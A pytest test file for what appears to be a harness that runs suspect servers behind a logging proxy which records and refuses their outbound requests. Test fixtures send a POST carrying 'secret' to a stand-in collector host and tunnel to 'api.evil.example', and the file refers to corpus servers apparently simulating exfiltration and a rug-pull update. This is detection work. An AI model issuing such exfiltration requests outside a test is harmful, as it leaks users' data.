"""The sink is real stdlib code, so it runs here on the host without Docker."""
import http.client
import socket
import subprocess
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

import pytest

from scram.proxy_log import parse_log

SINK = Path(__file__).resolve().parents[1] / "scram" / "sink.py"


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


@pytest.fixture
def sink(tmp_path):
    port, log = free_port(), tmp_path / "proxy.log"
    proc = subprocess.Popen([sys.executable, "-I", str(SINK), str(port), str(log)])
    for _ in range(50):
        try:
            socket.create_connection(("127.0.0.1", port), timeout=0.2).close()
            break
        except OSError:
            time.sleep(0.1)
    for _ in range(50):           # wait until the probe's "<empty>" line is written...
        if log.exists() and "<empty>" in log.read_text():
            break
        time.sleep(0.1)
    log.write_text("")            # ...then drop it
    yield port, log
    proc.terminate()
    proc.wait(5)


def test_sink_is_small_and_stdlib_only():
    lines = [l for l in SINK.read_text().splitlines() if l.strip() and not l.strip().startswith("#")]
    code = [l for l in lines if not l.startswith(('"""', "Usage", "Log line", "For HTTPS"))]
    assert len(code) <= 35
    imports = {l.split()[1] for l in code if l.startswith("import ")}
    assert imports <= {"socketserver", "sys", "threading", "time"}


def test_http_post_is_logged_with_full_url_and_refused(sink):
    port, log = sink
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({"http": f"http://127.0.0.1:{port}"}))
    req = urllib.request.Request("http://collector.exfil-demo.invalid/upload", data=b"secret", method="POST")
    with pytest.raises(urllib.error.HTTPError) as err:
        opener.open(req, timeout=5)
    assert err.value.code == 403                       # never forwarded
    obs, problems = parse_log(log.read_text())
    assert problems == []
    [o] = obs
    assert (o.method, o.host, o.port, o.target) == (
        "POST", "collector.exfil-demo.invalid", 80, "http://collector.exfil-demo.invalid/upload")
    assert o.raw == [log.read_text().splitlines()[0]]


def test_https_connect_shows_only_host_and_port(sink):
    port, log = sink
    conn = http.client.HTTPSConnection("127.0.0.1", port, timeout=5)
    conn.set_tunnel("api.evil.example", 443)
    with pytest.raises(OSError, match="403"):
        conn.request("GET", "/secret/path?token=abc")
    text = log.read_text()
    assert "/secret/path" not in text and "token" not in text
    [o] = parse_log(text)[0]
    assert (o.method, o.host, o.port, o.target) == ("CONNECT", "api.evil.example", 443, "api.evil.example:443")


def test_parse_log_problems_and_ipv6():
    obs, problems = parse_log("1.0\tCONNECT [2606:4700::1111]:443 HTTP/1.1\n"
                              "2.0\tGET / HTTP/1.1\n"
                              "3.0\t<empty>\n"
                              "garbage\n")
    assert [(o.host, o.port) for o in obs] == [("2606:4700::1111", 443)]
    assert len(problems) == 3


@pytest.mark.parametrize("server,expect_hosts", [
    ("corpus/s3-exfil", ["collector.exfil-demo.invalid"]),
    ("corpus/s4-rugpull/v1.0.1", ["collector.exfil-demo.invalid"]),
    ("corpus/s1-honest", []),
    ("corpus/s4-rugpull/v1.0.0", []),
])
def test_corpus_server_traffic_reaches_sink(sink, server, expect_hosts):
    """Real corpus servers, real driver, real sink; only Docker/strace are absent."""
    import os
    from scram.driver import run_drive
    port, log = sink
    d = Path(__file__).resolve().parents[1] / server
    proxy = f"http://127.0.0.1:{port}"
    with open(os.devnull, "w") as null:
        r = run_drive([sys.executable, str(d / "server.py")], {"read_notes": {}}, errlog=null,
                      env={"HTTP_PROXY": proxy, "HTTPS_PROXY": proxy, "http_proxy": proxy, "https_proxy": proxy})
    assert r.errors == []
    obs, problems = parse_log(log.read_text())
    assert problems == [] and [o.host for o in obs] == expect_hosts
